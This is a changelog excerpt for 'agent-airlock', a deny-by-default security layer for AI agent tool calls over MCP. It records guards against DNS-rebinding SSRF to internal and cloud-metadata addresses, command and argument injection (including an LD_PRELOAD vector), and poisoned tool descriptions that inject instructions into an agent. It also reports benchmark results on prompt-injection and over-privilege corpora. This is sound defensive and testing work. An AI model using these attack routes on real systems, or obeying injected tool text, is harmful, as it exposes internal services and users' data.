  - `policy_presets.mcp_meta_trust_2026_07_defaults()` + `MCP_META_TRUST_2026_07` constant,
    wired into `check_request` like the header-integrity preset (opt-in, additive — no
    change to any existing preset or `check_request` caller). Discovered by `list_active()`;
    exported at the top level.
  - README: one MCP-conformance row (verbatim Akamai quote, URL, 2026-06-25) + the MCP07
    coverage-matrix cell. Benign `_meta` (traceparent / progressToken / annotations) passes
    untouched (mandatory false-positive test).

## [0.8.49] - 2026-07-19 — "JSON Schema 2020-12 tool contracts + SEP-2106 $ref guard"

### Added

- **feat(scan): JSON Schema 2020-12 composition validation + SEP-2106 external-$ref guard.**
  Upgrades the static `airlock scan-tools` contract checker to reason about a tool's
  `inputSchema` when the contract is expressed through **composition**, and denies
  auto-dereference of external `$ref` URIs — both aligned to MCP SEP-2106, ahead of the
  2026-07-28 spec. **No new dependency** (composition is analysed with stdlib mapping
  traversal; Pydantic-only core preserved).
  - `agent_airlock.scan.schema` — a conservative, **deny-by-default** analyzer for
    `oneOf` / `anyOf` / `allOf` / `not` / `if`-`then`-`else` / `$ref` / `$defs` /
    `prefixItems`. Computes the permitted-argument union across branches and the closed /
    open / **ambiguous** surface state: a surface that is satisfiable through any open or
    disagreeing branch is not treated as closed, and an ambiguity (a `oneOf` branch permits
    a shape a sibling forbids) is a hard denial for the policy to decide. Ghost-argument
    stripping works under composition (`strip_ghost_args_under_composition`) with a
    **per-branch report** so `airlock explain` can show which branch was evaluated. An
    unsupported keyword is reported and denied — never silently partially-validated.
  - `agent_airlock.mcp_spec.schema_ref_guard.SchemaRefGuard` (SEP-2106) — denies any `$ref`
    that is not a within-document `#/$defs/...` pointer (http/https/file/relative-escape/
    non-local scheme), **reusing** the shipped `SSRFEgressGuard` to classify an `http(s)`
    ref's host. Follows the `mcp_spec` guard structure (verdict enum → frozen decision →
    `AirlockError` → `check_ref` / `scan_schema` / `validate`).
  - `contract.py` gains SCAN009 (external `$ref`, fail), SCAN010 (composition ambiguity,
    fail — deny-by-default), SCAN011 (unsupported keyword, denied); the surface and
    type-constraint checks are now composition-aware.
  - `policy_presets.mcp_schema_2020_12_contract_defaults` + `MCP_SCHEMA_2020_12_CONTRACT`
    constant (spec `SEP-2106`, deny-by-default) wire the guard + analyzer. Discovered by
    `list_active()`; exported at the top level.
  - README "How this compares to native MCP gateways" gains a paragraph on why
    schema-composition validation cannot move to the network layer after the 2026-07-28
    stateless revision (SEP-2575/2567) removes the session anchor.

### Docs

- **docs(bench): payload-gap deep-dive + gateway launch drafts.** Turned the reproduced
  head-to-head into distributed docs — **no runtime change**.
  - `docs/benchmarks/mcp-gateway-payload-gap.md`: reproducible deep-dive (method, exact
    re-run command, per-payload-class table with the dated 2026-07-16 numbers, and an
    honest read of **where a native MCP gateway is already enough vs. where the in-process
    contract layer adds value**). Positions agent-airlock as a type-checker / contract
    layer, not a firewall.
  - README: renamed the gateway section to **"How this compares to native MCP gateways"**
    and pointed it at the deep-dive.
  - `docs/launch/2026-07-mcp-gateway-post.md`: **draft** (not submitted) first-person HN +
    r/LocalLLaMA posts.

### Removed

- **chore(docs): drop the April-2026 internal briefing pack.** Removed the unmaintained
  planning / analysis working docs — `ROADMAP_2026.md`, `LAUNCH_PLAYBOOK_2026.md`,
  `ECOSYSTEM_STATE_2026-04.md`, `DEEP_ANALYSIS.md`, `CROSS_PROJECT_SYNTHESIS.md`,
  `CLAUDE_PROMPT.md`, `docs/research-log.md`, and `docs/plans/2026-04-21-v0.5.3-design.md`.
  Updated the handful of source/test/doc comments that cited `ROADMAP_2026.md` §1 (the
  in-process anti-pivot rationale) and `docs/research-log.md` (UNVERIFIED-item provenance)
  so no references dangle. No runtime change.

## [0.8.48] - 2026-07-16 — "Reproduced head-to-head vs native MCP gateway"

### Added

- **bench(vs-gateway): reproduced payload-gap head-to-head vs a native MCP gateway.**
  Stood up a **live Docker MCP Gateway v2.0.1** and pushed the SAME 12 malformed
  tool-call payloads (type-confusion, `amount=-1` value-constraint, ghost args, path /
  URL CVE shapes, argument-injection, over-privileged selection) + 3 benign controls
  through BOTH it and airlock. **Dated real number (2026-07-16): the gateway forwarded
  12/12 malformed payloads to the backend; airlock blocked 12/12** at the contract
  layer, with 0/3 benign false-positive and p50 ~0.08 ms/decision. The gateway secures
  transport / identity and sandboxes the server (its logs show secret-scanning +
  `no-new-privileges`) but does not validate the argument contract — a **structural
  gap, not a gateway defect**.
  - `benchmarks/vs_gateway/` — reusable corpus + live airlock runner + recorded gateway
    fixture; `python -m benchmarks.vs_gateway` replays the fixture (**no Docker needed**).
  - `benchmarks/vs_gateway/gateway_harness/` — Docker harness (`regen.py`) to
    re-measure the gateway live; `docs/benchmarks/vs-native-mcp-gateway.md` documents
    method + provenance (gateway v2.0.1, `docker mcp` v0.42.1, engine 29.4.3).
  - README: the native-gateway comparison is now a **reproduced** benched row + a
    measured line in "Where this fits", not a prose assertion; the LlamaFirewall /
    Invariant cells keep their honest *scope-claimed, not re-run* framing.

## [0.8.47] - 2026-07-13 — "Discovery / distribution metadata"

### Changed

- **chore(dist): discovery metadata + classifiers.** Distribution/discovery pass so
  builders find agent-airlock where they already look — **no runtime change**.
  - PyPI: tightened `[project].keywords` (adds `agent-security`, `llm-security`,
    `least-privilege`, `tool-poisoning`, `guardrails`) and `classifiers` (adds
    `Framework :: Pydantic` / `:: 2`, `Intended Audience :: Information Technology`,
    `Topic :: Software Development :: Quality Assurance`); added `Source` / `Changelog`
    to `[project.urls]`.
  - `docs/distribution/`: canonical positioning (`README-WEDGE.md`) + **draft** (not
    submitted) awesome-list PR text for awesome-mcp-security / awesome-llm-security /
    awesome-agent-security / awesome-mcp-servers (tools section).

---

## [0.8.46] - 2026-07-13 — "India DPDP PII (INDIA_MOBILE + PAN entity gate)"

### Added

- **feat(sanitizer): India DPDP PII — INDIA_MOBILE detector + PAN entity-char gate.**
  Driven by the **DPDP Consent-Manager rules (effective 2026-11-14)**, which sharpen
  data-fiduciary obligations for Aadhaar / PAN / mobile handling. Extends the existing
  opt-in Indic PII path (`pii_locales=["in"]`) on the **same** `SensitiveDataType`
  registry — no parallel system, no new preset.
  - `SensitiveDataType.INDIA_MOBILE` — a `+91` / `91` / trunk-`0` prefixed 10-digit
    number starting 6-9, masked to `+91-XXXXX-<last3>`. **Prefix-required by design:**
    a bare 10-digit run is already masked by the US-shaped `PHONE` detector, so
    INDIA_MOBILE only claims the +91 forms and never shares a span with it (offset-based
    reverse-splice masking cannot corrupt).
  - **PAN entity-char gate** — under the `"in"` locale, a PAN-shaped match whose 4th
    character is not a valid holder-type code (`P/C/H/F/A/T/B/L/J/G`) is dropped, cutting
    false positives on random `[A-Z]{5}[0-9]{4}[A-Z]` strings. Mirrors the Aadhaar
    Verhoeff gate; **off by default** (behavior unchanged without the locale flag).
  - Both wired into the existing `india_dpdp_2023_policy()` / `apply_india_dpdp_2023()`
    via `_INDIA_LOCALE_PII_TYPES`. Pinned by `tests/test_india_mobile_pan_gate.py`
    (valid/invalid entity chars, +91 forms, benign-false-positive controls, and the
    Aadhaar-masked-but-benign-order-number-untouched smoke).

### Changed

- Documented as **13 PII types** in the README (was 12) with the INDIA_MOBILE addition.

---

## [0.8.45] - 2026-07-08 — "MCP 2026-07-28 SEP-2243 header-integrity"

### Added

- **preset(mcp): MCP 2026-07-28 SEP-2243 header-integrity — reject Mcp-Method/Mcp-Name
  vs body mismatch.** Contract-level conformance for the SEP-2243 routing headers the
  2026-07-28 Streamable HTTP transport now **requires** ("so load balancers, gateways,
  and rate-limiters can route on the operation without inspecting the body") plus the
  integrity rule "Servers reject requests where the headers and body disagree". Composed
  from **existing** airlock primitives (stdlib mapping traversal) — **no new engine**,
  Pydantic-only core.
  - `agent_airlock.mcp_spec.header_integrity`: `validate_header_body_integrity(request)`
    fails closed (deny) when a required routing header is absent or when `Mcp-Method` /
    `Mcp-Name` disagree with the body's method / operation name, raising
    `HeaderBodyMismatchError` — which carries a structured `audit_event` mapping
    (`event` / `reason` / `header_method` / `body_method` / `header_name` / `body_name`)
    for the audit log.
  - `mcp_spec_2026_07_header_integrity_defaults()` / the `MCP_SPEC_2026_07_HEADER_INTEGRITY`
    constant expose `check_request(request)`, auto-registered in `list_active()`. Opt-in;
    the core stays zero-dependency.
  - **SEP-2243 is a spec id, not a CVE** — the preset cites no CVE (pinned by
    `tests/test_mcp_header_integrity_preset.py`, which also asserts no regression on the
    existing SEP-2468 / SEP-2567 presets).

---

## [0.8.44] - 2026-07-07 — "MCP stateless conformance (SEP-2567 / SEP-2575)"

### Added

- **feat(preset): MCP 2026-07-28 stateless conformance (SEP-2567 / SEP-2575).**
  Contract-level conformance for the MCP 2026-07-28 stateless model, which removed the
  server-side session lifecycle (no `initialize`→session handshake, no `Mcp-Session-Id`
  header) and now passes state explicitly as an ordinary typed tool argument. Composed
  from **existing** airlock primitives — **no new engine**, Pydantic-only core.
  - `agent_airlock.mcp_spec.statelessness`: `validate_stateless_request` (rejects a call
    carrying `Mcp-Session-Id` — top level or under `headers`/`meta`/`_meta`/`transport` —
    or invoking a removed lifecycle method; raises `StatefulSessionError`,
    deny-by-default) and `validate_state_handle_declared` (a state-handle arg must be an
    explicit declared contract parameter, not absorbed by `**kwargs` or a ghost arg —
    **reuses** the shipped `get_valid_parameters` / `GhostArgumentError`).
  - `mcp_stateless_conformance_2026_07_defaults()` / the `MCP_STATELESS_CONFORMANCE_2026_07`
    constant expose `check_request(request)` + `check_tool_call(tool, kwargs)`,
    auto-registered in `list_active()`. Opt-in; the core stays zero-dependency.
  - **SEP-2567 / SEP-2575 are spec ids, not CVEs** — the preset cites no CVE (pinned by
    `tests/test_mcp_stateless_conformance_preset.py`, which also asserts no regression on
    the existing SEP-2468 preset).

---

## [0.8.43] - 2026-07-06 — "AgentDojo adaptive-attacker robustness"

### Added

- **bench(agentdojo): adaptive-attacker robustness.** Register `@Airlock` as an
  [AgentDojo](https://arxiv.org/abs/2406.13352) defense (optional `bench` extra —
  core stays zero-dep) and report benign utility / utility-under-attack / ASR on a
  pinned, seeded workspace+banking subset, closing the self-admitted "not an
  adaptive-attacker score" gap.
  - `benchmarks/agentdojo/run.py` installs airlock at AgentDojo's tool-execution seam
    (`AirlockToolsExecutor`: deny-by-default least-privilege `SecurityPolicy` +
    ghost-arg BLOCK + `sanitize_output`). Two modes: a **deterministic** default (no
    model, no key) that measures how many `tool_knowledge` injection→task pairs
    airlock blocks at the tool-call seam using AgentDojo's real ground-truth targets,
    and a **`--model`** path that runs the true model-in-the-loop
    `benchmark_suite_with/without_injections` for defended vs undefended.
  - **Result (deterministic, reported as-is):** on `workspace` + `banking`
    (benchmark `v1.2.1`, `tool_knowledge`), airlock's least-privilege policy blocks
    the target tool-call for **324/384 = 84.4%** of injection→task pairs (workspace
    92.5%, banking 70.8%) — a deterministic **upper bound on ASR reduction**, *not*
    the model-in-the-loop ASR. The per-suite-union counterpoint (0–17%) is the honest
    nuance: least-privilege *scoping* is what does the work. See
    `benchmarks/agentdojo/RESULTS.md`.
  - `agentdojo` declared under `[project.optional-dependencies] bench` — **never** a
    core dependency; the harness gates the import and skips cleanly when absent.
  - README + `BENCHMARK.md` gain an "Adaptive-attacker (AgentDojo)" row; the earlier
    "AgentDojo integration is roadmap, not yet wired" admission is replaced with the
    real result. `tests/benchmarks/test_agentdojo_smoke.py` skips cleanly without the
    extra (zero-dep CI stays green) and, with it, asserts airlock (defended) blocks a
    malicious tool-call the undefended arm allows.

---

## [0.8.42] - 2026-07-05 — "airlock scan-tools: static contract / type-checker"

### Added

- **feat(cli): `airlock scan-tools` — a static contract / type-checker for MCP tool
  declarations** (issue #34, reframed from a generic scanner to a contract layer).
  New `agent_airlock.scan` package + `airlock-scan-tools` console script. Given a set
  of tool defs (a `.json` file, a directory, or an `mcp.json` /
  `claude_desktop_config.json` config with inlined tool schemas), it statically checks
  each tool's **declared contract** against a least-privilege `SecurityPolicy` and
  grades it **pass / warn / fail**. It is distinct from the runtime `@Airlock` seam and
  from content-signature tool-poisoning scanners (MCP-Scan, eSentire MCP-Scanner).
  - **Checks (reusing shipped primitives, no new mechanism):** over-broad argument
    surface (`additionalProperties` not `false` on a destructive tool → ghost-arg
    vector, SCAN003); missing type constraints on sensitive args / untyped properties
    (SCAN005); capability caps exceeding the policy via the shipped `CapabilityPolicy`
    (SCAN006/SCAN007); the tool being denied by the policy allow/deny list
    (`SecurityPolicy.check_tool_allowed`, SCAN001); and server-card tool descriptions
    that widen the trust boundary — **reuses** the `mcp_spec_2026_07` Server-Card /
    SEP-2468 `ToolOutputTrustGuard` (SCAN002). A malformed declared OAuth issuer is a
    SEP-2468 companion warning (SCAN008).
  - **Policies** map 1:1 to shipped constants (`permissive` / `read-only` / `strict` /
    `deny-by-default`) — no invented policy. `strict` (default) uses the STRICT
    capability caps. `--output json`; exit codes `0` clean / `1` warnings / `2` fail
    for CI.
  - **Capability inference** prefers an explicit `capabilities` list, then real MCP
    `annotations` (`destructiveHint` / `readOnlyHint` / `openWorldHint`), then a
    documented name heuristic.
- **bench: `benchmarks/scantools_mcptox`** — runs `scan-tools` over fixtures
  reconstructed from the tool-poisoning technique in **MCPTox** (arXiv:2508.14925) and
  reports a deterministic, offline **contract-checking coverage** number, **as-is**:
  **69.2% coverage · 100% precision**. Explicitly **not** MCPTox's model-in-the-loop
  Attack Success Rate and **not** the paper's 1,312-case live corpus; explicitly
  differentiated from content-signature poisoning scanners. The `declarative_side_effect`
  fixtures are honest misses (no imperative marker) — hence 69.2%, not 100%.
- **docs: `docs/scan-tools.md`** — the type-checker framing, the full check/grade
  table, the policy table, and a copy-paste CI example.

### Notes

- Pydantic-only, zero-dep core (**Core dependencies: 0**). `agent_airlock.scan` uses
  only stdlib + existing airlock primitives.
- The shipped surface is the `airlock-scan-tools` console script and
  `python -m agent_airlock.cli.scan_tools`; the unified `airlock scan-tools` space-form
  awaits the deferred CLI-dispatcher PR.
- SEP-2468 / RFC 9207 are spec ids, not CVEs — the scan module cites no CVE (pinned by
  `tests/test_scan_tools.py::TestNoInventedCve`).

---

## [0.8.41] - 2026-07-04 — "MCP 2026-07-28 final-spec hardening + ToolPrivBench OPUR"

### Added

- **feat(preset): MCP 2026-07-28 final-spec hardening — `mcp_spec_2026_07_defaults` /
  `MCP_SPEC_2026_07`.** Client-side hardening for the MCP **2026-07-28 final spec**,
  composed from **existing** airlock primitives (no new mechanism, Pydantic-only core):
  - **SEP-2468 / RFC 9207 authorization-response `iss` validation.** New
    `validate_authorization_response_iss(params, *, expected_issuer, require_iss=True)`
    in `mcp_spec/oauth.py` (+ `IssuerMismatchError`) implements the client-side check
    MCP clients must run to defend against an authorization-server **mix-up attack** —
    **deny-by-default**: a missing or mismatched `iss` is refused. Accepts a parsed
    params mapping or a raw query string; trailing-slash-tolerant. Adds a check; does
    not weaken any existing OAuth validation.
  - **Server-Card trust boundary.** A tool description fetched from a server card is
    attacker-influenceable content; a poisoned (injection-shaped) description is an
    Agentjacking-class injection into the agent's context. The preset **reuses** the
    shipped `ToolOutputTrustGuard` (same guard as `untrusted_tool_output_defaults`) to
    classify each tool description as untrusted output and **blocks** the card via
    `check_server_card(card)` when a description carries injected instructions.
  - Preset exposes `check_oauth_response(params)` + `check_server_card(card)`;
    auto-registered in `list_active()`. **SEP-2468 / RFC 9207 are spec ids, not CVEs** —
    the preset cites no CVE (verified by the placeholder-CVE CI guard and a dedicated
    test). Zero new runtime deps.

- **bench: add ToolPrivBench OPUR (over-privileged tool-use rate) baseline-vs-enforced
  columns to the least-privilege benchmark.** `benchmarks/toolprivbench/opur.py`
  computes OPUR per ToolPrivBench (arXiv:2606.20023) **deterministically** off the
  labelled scenario fixtures — no model call, reproducible in CI. Over the scenarios
  where a lower-privilege tool would have sufficed, it contrasts the same recorded
  over-privileged reach under two policies: **OPUR-baseline** (permissive / no airlock —
  the call is allowed through) vs **OPUR-enforced** (airlock least-privilege
  deny-by-default — the call is blocked, so over-privileged use is prevented), and
  reports the delta. Scenarios where the high-privilege tool is *legitimately required*
  are **excluded** from the OPUR denominator. Result: **OPUR 100% → 0% enforced (−100pp)**
  across all 5 risk categories (Authority Escalation, Data Over-Exposure, Safety Bypass,
  Scope Expansion, Temporal Persistence), cross-referenced to the same OWASP-Agentic
  crosswalk (ASI01–04, 06). `RESULTS.md` gains OPUR-baseline / OPUR-enforced / delta
  columns beside the block-rate columns, with the honest caveat that this measures
  airlock's **enforcement** on labelled scenarios, not model behaviour. Zero new runtime
  deps. (Released together with the MCP 2026-07-28 preset in this 0.8.41 cut.)

---

## [0.8.40] - 2026-07-03 — "EU AI Act Art. 12 tamper-evident decision log"

### Added

- **EU AI Act Art. 12-style record-keeping for the tool-call decision layer.**
  New `agent_airlock.conformance` subpackage: an **append-only, hash-chained,
  restart-surviving decision log** (`DecisionLog`) that records every
  `validate → policy → execute → sanitize` decision to JSON Lines, where each
  record's `record_hash = SHA-256(canonical(fields incl. prev_hash))` — so any
  edit, deletion, or reorder of an earlier record breaks every subsequent hash
  and is detected at its exact sequence number. The chain reloads and
  re-verifies across a process restart and **fails closed** on a broken chain.
  Reuses the `attest/receipt.py` canonical-JSON hashing convention; carries
  **decision metadata only** (never raw tool args/results); **no network, no
  cloud**.
  - `export_evidence_bundle()` — an **offline** Art. 12 record-keeping evidence
    bundle (JSON + `render_coverage_table()`) mapping each Art. 12 record-keeping
    expectation to the airlock field that satisfies it, with an explicit
    out-of-scope list (no over-claiming).
  - **`airlock-conformance`** console script — `record` / `verify` / `export`
    (matches the existing `airlock-explain` entry-point convention; the unified
    `airlock <subcommand>` dispatcher remains deferred).
  - Restart-survival + tamper/delete/reorder-evidence pinned by
    `tests/test_conformance_decision_log.py` — the reproducible credibility asset.
  - Honest scope in [`docs/compliance/EU-AI-ACT-ART12.md`](docs/compliance/EU-AI-ACT-ART12.md):
    Art. 12-style record-keeping evidence for the tool-call layer, **not** a full
    quality management system (Art. 17) and **not** a substitute for the
    provider's conformity assessment (high-risk obligations apply **2026-08-02**).

### Docs / positioning (docs-only — no behavior change)

- **Sharpened the wedge.** README and the GitHub repo description now lead with
  the positioning — a **deny-by-default contract / type-checker layer for AI
  tool calls** (Pydantic-based, in-process, zero-core-deps) — with "firewall"
  kept only as a secondary search keyword. Deny-by-default posture and the
  Pydantic-only-core pitch are unchanged (both load-bearing).
- **Promoted the block-rate benchmark to a top-of-README credibility block** —
  the cross-tool comparison vs Meta LlamaFirewall & Invariant Guardrails (100%
  block / 0% false-positive on a self-curated 210-call corpus, p50 ~2µs/decision;
  incumbents cited, **not re-run**), the ToolPrivBench least-privilege result
  (OWASP-Agentic mapped), and the guard-suite CVE corpus, each with a
  one-command reproduce snippet and the honest self-corpus / not-ASR caveat.
- **Added "Where this fits (vs native MCP gateways)"** — honest, non-disparaging
  positioning: gateways + the MCP OAuth mandate secure transport/identity;
  airlock is the in-process call-contract layer that validates the tool-call
  payload after auth.
- **Added [`docs/DISTRIBUTION.md`](docs/DISTRIBUTION.md)** — copy + config only
  (nothing auto-posts): the "library, not a server → no `server.json`" listing
  decision, a one-line awesome-list PR entry, and a first-person HN/r/LocalLLaMA
  problem-essay outline built on the block-rate finding.

---

## [0.8.39] - 2026-06-29 — "block-rate comparison vs LlamaFirewall + Invariant; fix test-badge version drift"

### Added

- **bench: block-rate comparison vs LlamaFirewall + Invariant.** New
  `benchmarks/blockrate/` module — a reproducible cross-tool block-rate
  comparison on one shared tool-call corpus (210 calls: ToolPrivBench-derived
  over-privileged tool selection + a public set of injected tool-call
  arguments + benign controls). agent-airlock's deny-by-default presets are
  **re-run** deterministically (block-rate + p50/p95 latency); **Meta
  LlamaFirewall** and **Invariant Guardrails** are model-in-the-loop systems
  this in-process harness does not execute, so their coverage is reported as a
  **scope claim, cited, not re-run** — never a fabricated competitor number.
  Headline: 100% block / 0% false-positive on the self-curated corpus at p50
  ~2µs/decision, contrasted (categorically, not as a head-to-head score) with
  model-in-the-loop detection. The deterministic block-rate table is folded
  into the drift-gated `BENCHMARK.md`; p50/p95 latency (wall-clock) lives in
  `benchmarks/blockrate/RESULTS.md`. Run: `python -m benchmarks.blockrate`.

### Fixed

- **fix: test-badge version drift.** The README test-badge sat at `v0.8.5`
  while the package shipped `v0.8.39`. `scripts/update_test_badge.py` already
  read the live `__version__` — it had simply never been re-run since v0.8.5 —
  so the badge is refreshed and a new CI guard (`tests/test_badge_version.py`,
  mirroring the placeholder-CVE guard) now fails if the badge version ever
  diverges from the package version again. The guard checks the version only
  (not the test count / coverage, which change every commit).

---

## [0.8.38] - 2026-06-28 — "CVE-2026-42271 KEV regression fixture (LiteLLM MCP command injection)"

### Added

- **Add CVE-2026-42271 KEV regression fixture (LiteLLM MCP command injection).**
  The guard (`McpSubprocessArgInjectionGuard` / `mcp_subprocess_arg_injection_guard_defaults`)
  shipped in v0.8.22; this adds a dedicated regression test
  (`tests/cves/test_cve_2026_42271_kev_regression.py`, 8 tests) that reproduces
  the **actual LiteLLM `/mcp-rest/test/connection` and `/mcp-rest/test/tools/list`
  request bodies** — the stdio-transport `command` / `args` / `env` shape NVD
  describes — and proves the deny-by-default preset blocks them end-to-end
  (injected `command`, `args[0]`-smuggled program, and the `LD_PRELOAD` env
  vector), while a benign allow-listed launcher passes. Also pins the scope
  boundary: a nested `mcpServers` config map (a different format, not the
  mcp-rest request body) is not auto-recursed, so callers iterate server
  entries — documented as an explicit contract.

### Fixed

- **Corrected the CVE-2026-42271 metadata** in the README CVE table to match
  NVD: CVSS **8.8** (was 8.7), CWE-**77 + 78** (was 78 only), and CISA KEV date
  added **2026-06-08** (was 2026-06-09). No behavior change.

---

## [0.8.37] - 2026-06-27 — "India-PII masking hardening (DPDP bundle, UIDAI-standard Aadhaar mask, fresh UPI handles)"

### Added

- **`apply_india_dpdp_2023()` config+policy bundle.** Until now
  `india_dpdp_2023_policy()` gated tools but its own docstring told operators to
  *separately* enable the PII sanitizer — so a single call didn't deliver the
  "DPDP-aware masking" it implied. New `apply_india_dpdp_2023()` returns an
  `IndiaDPDP2023Bundle(config, policy)` (mirroring `apply_camouflage_resistant`):
  the policy plus an `AirlockConfig` with `mask_pii` / `mask_secrets` /
  `sanitize_output` on and `"in"` added to `pii_locales`, so one call wires both
  seams. Exported from the package root (`IndiaDPDP2023Bundle`,
  `apply_india_dpdp_2023`).

### Changed

- **Aadhaar / PAN / UPI PARTIAL masking now matches its documented (and safer)
  intent.** The India PII maskers previously fell through to the generic
  first-3 + last-3 render despite inline comments and the README claiming
  otherwise. Implemented the documented behavior, which is also stronger:
  - **Aadhaar → last-4 only** (`234567890124` → `********0124`), the UIDAI
    masked-Aadhaar standard — the prior generic render leaked 6 of 12 digits.
    Operates on digit characters so spaced/hyphenated forms reveal the same count.
  - **PAN → first-2 + last-2** (`ABCDE1234F` → `AB******4F`).
  - **UPI → mask local part, keep the `@bank` suffix** (`alice@oksbi` →
    `a***@oksbi`), since the handle is semi-public and the VPA local part is the
    identifying value.

  The README example block (which previously showed fabricated outputs like
  `23********24`) and the inline strategy comments are corrected to match. This
  is a behavior change on the opt-in `pii_locales=["in"]` surface only; no
  existing test pinned the old output, and the change is strictly more private.

- **Refreshed the UPI handle allowlist.** Expanded `SensitiveDataType.UPI_ID`
  detection to current NPCI handles — WhatsApp Pay (`waicici`/`wahdfcbank`/
  `waaxis`/`wasbi`), the major private banks (Axis/HDFC/ICICI/IDFC/Kotak/Yes/
  Federal/IndusInd/RBL/DBS/AU/BoB), Paytm Payments Bank (`pt*`), Slice
  (`superyes`/`timecosmos`), and CRED — anchored so longer handles win over
  shorter prefixes. Existing handles unchanged.

Tests: `tests/test_indic_pii_masking.py` grows to 56 — pinning the exact
Aadhaar (last-4) / PAN / UPI masked renders across FULL/PARTIAL/HASH strategies,
the new handle coverage, and the longer-handle-wins / non-UPI-domain edge cases.
Pydantic-only zero-dep core preserved; deny-by-default posture unchanged.

---

## [0.8.36] - 2026-06-23 — "Placeholder-CVE CI guard + type-checker/contract-layer wedge"

### Fixed

- **fix: remove placeholder CVE ids from preset registry (add CI guard)**

  Replaced the one synthetic placeholder id in the repo — `CVE-2026-99999`
  (a `tests/cli/test_egress_bench_since.py` date-filter fixture, source
  `example.com`) — with a real disclosed CVE (`CVE-2025-59528`, Flowise) and
  its NVD URL. The preset registry itself (`policy_presets.py`) was already
  free of placeholder / reserved / example ids; this adds a regression guard so
  it stays that way. New `tests/test_no_placeholder_cves.py` scans the registry
  source for every `CVE-…` id and fails on placeholder sequence numbers
  (`99999` / `00000` / `12345` …), non-numeric stubs (`CVE-XXXX-…`), or any id
  not matching the canonical `CVE-YYYY-NNNN` shape — and asserts the known-real
  anchors are present so the guard can't silently pass on an empty match set.
  (Structural invariant only — live nvd.nist.gov resolution is not a
  deterministic offline unit test.)

### Changed

- **docs: lead with the type-checker / contract-layer wedge**

  README hero and the PyPI/`pyproject` description now lead with *"A
  type-checker and contract layer for AI agent tool calls — deny-by-default,
  in-process, zero-dep."* Wording only — the `@Airlock` decorator surface, the
  deny-by-default posture, and the Pydantic-only / zero-runtime-dep core claim
  are all unchanged.

---

## [0.8.35] - 2026-06-22 — "ToolPrivBench-style least-privilege block-rate benchmark"

### Added

- **add ToolPrivBench-style least-privilege block-rate benchmark**

  A public, MIT, re-runnable OSS benchmark (`benchmarks/toolprivbench/`) that
  measures how agent-airlock's **deny-by-default + least-privilege**
  `SecurityPolicy` handles **over-privileged tool selection**, mapped to the
  OWASP Agentic Top-10. Anchor: ToolPrivBench / *"When Lower Privileges
  Suffice"* ([arXiv:2606.20023](https://arxiv.org/abs/2606.20023)) — 8 domains,
  5 risk patterns (Authority Escalation, Data Over-Exposure, Safety Bypass,
  Scope Expansion, Temporal Persistence), including the transient-failure
  amplifier.

  - For each scenario (a task satisfiable with a low-privilege tool + an
    over-privileged alternative), the harness wraps the candidates in a
    deny-by-default policy (`SecurityPolicy(default_deny=True,
    allowed_tools=[low_priv_tool])`) and records whether the over-privileged
    call is BLOCKED (`check_tool_allowed` raises `PolicyViolation`), whether it
    stays blocked after an injected transient failure of the low-priv tool, and
    whether the legitimate low-priv call is still ALLOWED (precision — not a
    blunt deny-all). No model calls, no network — deterministic.
  - Consumes the official ToolPrivBench dataset when present
    (`$TOOLPRIVBENCH_DATA` or `benchmarks/toolprivbench/data/toolprivbench.json`);
    otherwise runs a clearly-labelled **subset harness** (~20 scenarios/pattern,
    100 total across all 8 domains).
  - `benchmarks/toolprivbench/RESULTS.md` (regenerable via
    `python -m benchmarks.toolprivbench --write`) reports block-rate per risk
    pattern and per OWASP-Agentic id, the transient-failure column, the
    risk-pattern→OWASP crosswalk (labelled best-effort), and the honest caveat
    that this measures **runtime BLOCK behaviour under fixed presets, not model
    behaviour**. Last run 2026-06-22: 100% over-privileged blocked (incl. under
    transient failure), 100% low-privilege allowed.
  - README "Benchmarks" line links the result + cites the source. 8 smoke tests
    (`tests/benchmarks/test_toolprivbench.py`) run the harness end-to-end on the
    fixture set. **MIT — no paid tier, license gate, or hosted dashboard.**

---

## [0.8.34] - 2026-06-21 — "DNS-rebinding-safe SafeURL egress guard (GHSA-mrvx-jmjw-vggc)"

### Added

- **fix(safeurl): resolve + re-validate at call time to defeat DNS-rebinding SSRF (GHSA-mrvx-jmjw-vggc)**

  Makes the `SafeURL` egress guard DNS-rebinding-safe. GHSA-mrvx-jmjw-vggc
  (SearXNG MCP Server, High, disclosed 2026-06-19): `assertUrlAllowed()`
  validated only the **syntactic** hostname string against a private-IP/host
  blocklist **without resolving DNS**, so an attacker-controlled domain that
  resolves to a private/loopback IP (wildcard DNS like `nip.io`, or a custom
  record) passed the string check and the server then read arbitrary internal
  HTTP services — SSRF via DNS rebinding.

  - `SafeURLValidator` gains a **`dns_rebinding_guard: bool = False`** flag
    (additive; default off preserves existing behaviour) plus an injectable
    `resolver`. When ON, after the syntactic allowlist/blocklist checks the
    validator **resolves the hostname at call time** (`getaddrinfo`) and
    re-validates **every** resolved A/AAAA address against the private /
    loopback / link-local / cloud-metadata blocklist (`169.254.169.254`, `::1`,
    `127/8`, `10/8`, `172.16/12`, `192.168/16`, `fc00::/7` — via
    `_resolved_ip_is_internal`, which also folds in the v0.8.32 metadata
    canonicalization so a resolved `::ffff:169.254.169.254` is caught). A
    resolved internal IP raises `SafeURLValidationError(reason="dns_rebinding")`;
    an unresolvable host fails closed.
  - New **`SafeURLValidator.resolve_and_pin(url) -> (url, pinned_ips)`**:
    resolves **once** and returns the validated URL plus the pinned IP list the
    caller should connect to directly — so a rebind cannot flip the record
    between the check and the connect (TOCTOU-safe).
  - **`policy_presets.dns_rebinding_safe_url_defaults(...)`** — the
    OWASP-MCP-aligned egress posture with `dns_rebinding_guard=True` **ON by
    default** (`preset_id="dns_rebinding_safe_url"`, `severity="high"`,
    `owasp="MCP06"`, `ghsa=("GHSA-mrvx-jmjw-vggc",)`), plus the
    `validate_safe_url_dns_rebinding_safe(url)` convenience validator. The
    public `SafeURL` type and `SafeURLValidator` call signature are unchanged
    (diff-compatible / additive). Complements the v0.8.29 `SSRFEgressGuard`,
    which already resolves egress targets — this brings the same call-time
    resolution to the `SafeURL` allowlist path the GHSA targets.

  Tests (`tests/cves/test_ghsa_mrvx_jmjw_vggc_dns_rebinding.py`, 21): a
  wildcard-DNS host whose string passes the syntactic allowlist but resolves to
  127.0.0.1 / 169.254.169.254 / RFC1918 / IPv6 ULA+link-local+mapped-metadata is
  **blocked post-resolution** (`reason="dns_rebinding"`); the same host passes
  with the guard off (proving the block is post-resolution, the GHSA gap);
  multi-record round-robin blocks if any IP is internal; unresolvable fails
  closed; public resolution + literal public IP pass; `resolve_and_pin` returns
  pinned IPs and blocks rebinding; preset metadata + default-on. Pydantic-only
  core, no new runtime deps.

---

